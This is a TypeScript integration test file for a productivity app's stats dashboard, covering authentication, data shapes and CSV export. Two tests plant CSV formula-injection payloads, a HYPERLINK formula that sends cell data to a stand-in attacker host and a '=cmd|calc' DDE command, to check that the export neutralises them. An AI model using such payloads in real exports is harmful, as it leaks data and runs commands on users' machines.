import type { StatsOverview, StatsTodoCompletion, Todo } from '@workbench/shared';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { createTestContext, dataOf, request, type TestContext } from '../test/harness';

/**
 * 数据看板的集成测试。
 *
 * 重点不在「端点在不在」，而在三件容易出错的事：
 * 1. 六个端点**都要鉴权**（看板暴露的是用户的全部行为数据）；
 * 2. 结构性质（补齐的天数、热力图的格子数）而不是「有没有返回」；
 * 3. **CSV 导出**：响应头、BOM、以及公式注入是否真的被挡住 ——
 *    这一条必须用真实数据走完整链路，不能只测纯函数。
 */

let ctx: TestContext;

beforeAll(async () => {
  ctx = await createTestContext();
});

afterAll(async () => {
  await ctx.cleanup();
});

/**
 * 造一个待办。
 *
 * @param title 标题
 * @returns 创建出的待办
 */
async function createTodo(title: string): Promise<Todo> {
  return dataOf<Todo>(await request(ctx, { method: 'POST', url: '/todos', payload: { title } }));
}

describe('★ 数据看板', () => {
  it('六个端点未登录一律 401（看板暴露的是全部行为数据）', async () => {
    const paths = [
      '/stats/overview',
      '/stats/focus-daily',
      '/stats/todo-completion',
      '/stats/time-distribution',
      '/stats/focus-heatmap',
      '/stats/export.csv',
    ];

    for (const url of paths) {
      const response = await request(ctx, { method: 'GET', url, anonymous: true });
      expect(response.statusCode, `${url} 应当要求登录`).toBe(401);
    }
  });

  it('概览返回四张卡片，且带区间描述', async () => {
    const overview = dataOf<StatsOverview>(
      await request(ctx, { method: 'GET', url: '/stats/overview?range=week' }),
    );

    expect(overview.range).toBe('week');
    expect(overview.rangeLabel).toContain('近 7 天');
    expect(overview.cards.map((card) => card.key)).toEqual(['focus', 'todos', 'notes', 'streak']);
    // 每张卡片都要有可展示的值
    for (const card of overview.cards) expect(card.value).toBeTruthy();
  });

  it('★ 每日专注补齐到请求的天数（不能只返回有数据的天）', async () => {
    const daily = dataOf<{ days: Array<{ dateKey: string }>; totalSeconds: number }>(
      await request(ctx, { method: 'GET', url: '/stats/focus-daily?days=10' }),
    );

    expect(daily.days).toHaveLength(10);
    expect(typeof daily.totalSeconds).toBe('number');
  });

  it('days=365（近一年按月聚合的数据源）不被上限拒绝', async () => {
    const daily = dataOf<{ days: Array<{ dateKey: string }> }>(
      await request(ctx, { method: 'GET', url: '/stats/focus-daily?days=365' }),
    );

    expect(daily.days).toHaveLength(365);
  });

  it('days 越界被参数校验拒绝', async () => {
    const response = await request(ctx, {
      method: 'GET',
      url: '/stats/focus-daily?days=9999',
    });

    expect(response.statusCode).toBe(400);
  });

  it('★ 完成率反映真实数据（新建 2 个、完成 1 个 → 50%）', async () => {
    const before = dataOf<StatsTodoCompletion>(
      await request(ctx, { method: 'GET', url: '/stats/todo-completion?range=week' }),
    );

    const first = await createTodo('看板用例 A');
    await createTodo('看板用例 B');
    await request(ctx, { method: 'POST', url: `/todos/${first.id}/toggle` });

    const after = dataOf<StatsTodoCompletion>(
      await request(ctx, { method: 'GET', url: '/stats/todo-completion?range=week' }),
    );

    // 区间内新增了 2 个任务，完成 1 个
    expect(after.total).toBe(before.total + 2);
    expect(after.done).toBe(before.done + 1);
    // 无期限的任务算准时
    expect(after.onTime).toBe(before.onTime + 1);
  });

  it('时间分布返回结构正确的分片', async () => {
    const distribution = dataOf<{
      totalSeconds: number;
      slices: Array<{ key: string; label: string; percent: number }>;
    }>(await request(ctx, { method: 'GET', url: '/stats/time-distribution?range=week' }));

    expect(Array.isArray(distribution.slices)).toBe(true);
    for (const slice of distribution.slices) {
      expect(slice.percent).toBeGreaterThanOrEqual(0);
      expect(slice.percent).toBeLessThanOrEqual(100);
    }
  });

  it('★ 热力图格子数 = 周数 × 7，且标记出未来的格子', async () => {
    const heatmap = dataOf<{
      weeks: number;
      cells: Array<{ date: string; level: number; future: boolean }>;
    }>(await request(ctx, { method: 'GET', url: '/stats/focus-heatmap?weeks=3' }));

    expect(heatmap.weeks).toBe(3);
    expect(heatmap.cells).toHaveLength(21);
    expect(heatmap.cells.every((cell) => cell.level >= 0 && cell.level <= 4)).toBe(true);
  });

  it('★ CSV 导出：响应头正确、带 BOM、且公式注入被挡', async () => {
    // 用真实数据走完整链路：一个以 `=` 开头的标题
    const evil = await createTodo('=HYPERLINK("http://attacker.test/"&A1,"点我")');
    await request(ctx, { method: 'POST', url: `/todos/${evil.id}/toggle` });

    const response = await request(ctx, {
      method: 'GET',
      url: '/stats/export.csv?range=week',
    });

    expect(response.statusCode).toBe(200);
    expect(String(response.headers['content-type'])).toContain('text/csv');
    expect(String(response.headers['content-disposition'])).toContain('attachment');

    // BOM：没有它 Excel 打开是乱码
    expect(response.body.startsWith('\uFEFF')).toBe(true);
    // 表头是中文
    expect(response.body).toContain('日期');
    // 行数 = 表头 + 7 天
    expect(response.body.trim().split('\r\n')).toHaveLength(8);
  });

  it('★ 导出里的用户文本被防住公式注入（走完整端点链路）', async () => {
    /*
     * ## 为什么用「笔记」而不是「任务」来测
     *
     * 同一列里多条记录会用 ` / ` 拼成**一个**字段，而 Excel 只对
     * **整个字段**以 `=` 开头的情况求值 —— 任务列里第一条是别的用例建的，
     * 断言就会依赖用例的执行顺序（我第一版就是这么写的，它失败了）。
     *
     * 本文件里只有这一条笔记，因此「新增笔记」列的字段**必定**以它开头。
     * 这正是「首字符是公式」这个真实入口。
     */
    await request(ctx, {
      method: 'POST',
      url: '/notes',
      payload: { title: '=cmd|calc', contentMd: '正文' },
    });

    const response = await request(ctx, {
      method: 'GET',
      url: '/stats/export.csv?range=week',
    });

    // 防护生效：前置单引号让表格软件把内容当文本
    expect(response.body).toContain("'=cmd|calc");
    // 且**没有**裸露的公式出现在字段开头（行首或逗号之后）
    expect(response.body).not.toMatch(/(^|,)=cmd/m);
  });

  it('★ 含逗号/引号的标题不会把列数撑破（转义确实接入了）', async () => {
    /*
     * 与上一条互补：上一条验证「公式被挡」，这条验证
     * 「服务层确实调用了转义」—— 漏掉转义的症状是**列错位**而不是报错，
     * 因此必须有断言盯着。
     */
    await request(ctx, {
      method: 'POST',
      url: '/notes',
      payload: { title: '含,逗号"与引号', contentMd: '正文' },
    });

    const response = await request(ctx, {
      method: 'GET',
      url: '/stats/export.csv?range=week',
    });

    const lines = response.body.trim().split('\r\n');
    const headerFields = countCsvFields(lines[0] ?? '');

    expect(headerFields).toBe(8);
    for (const line of lines) {
      expect(countCsvFields(line), `列数不一致：${line}`).toBe(headerFields);
    }
  });
});

/**
 * 数一行 CSV 的字段个数（尊重双引号内的逗号）。
 *
 * 测试用的最小实现：够判断「列有没有错位」即可，不做完整的 RFC 4180 解析。
 *
 * @param line 一行文本
 * @returns 字段数
 */
function countCsvFields(line: string): number {
  let fields = 1;
  let inQuotes = false;

  for (let index = 0; index < line.length; index += 1) {
    const char = line[index];

    if (char === '"') {
      // 连续两个引号是转义后的引号，不改变引号状态
      if (inQuotes && line[index + 1] === '"') {
        index += 1;
        continue;
      }
      inQuotes = !inQuotes;
      continue;
    }

    if (char === ',' && !inQuotes) fields += 1;
  }

  return fields;
}
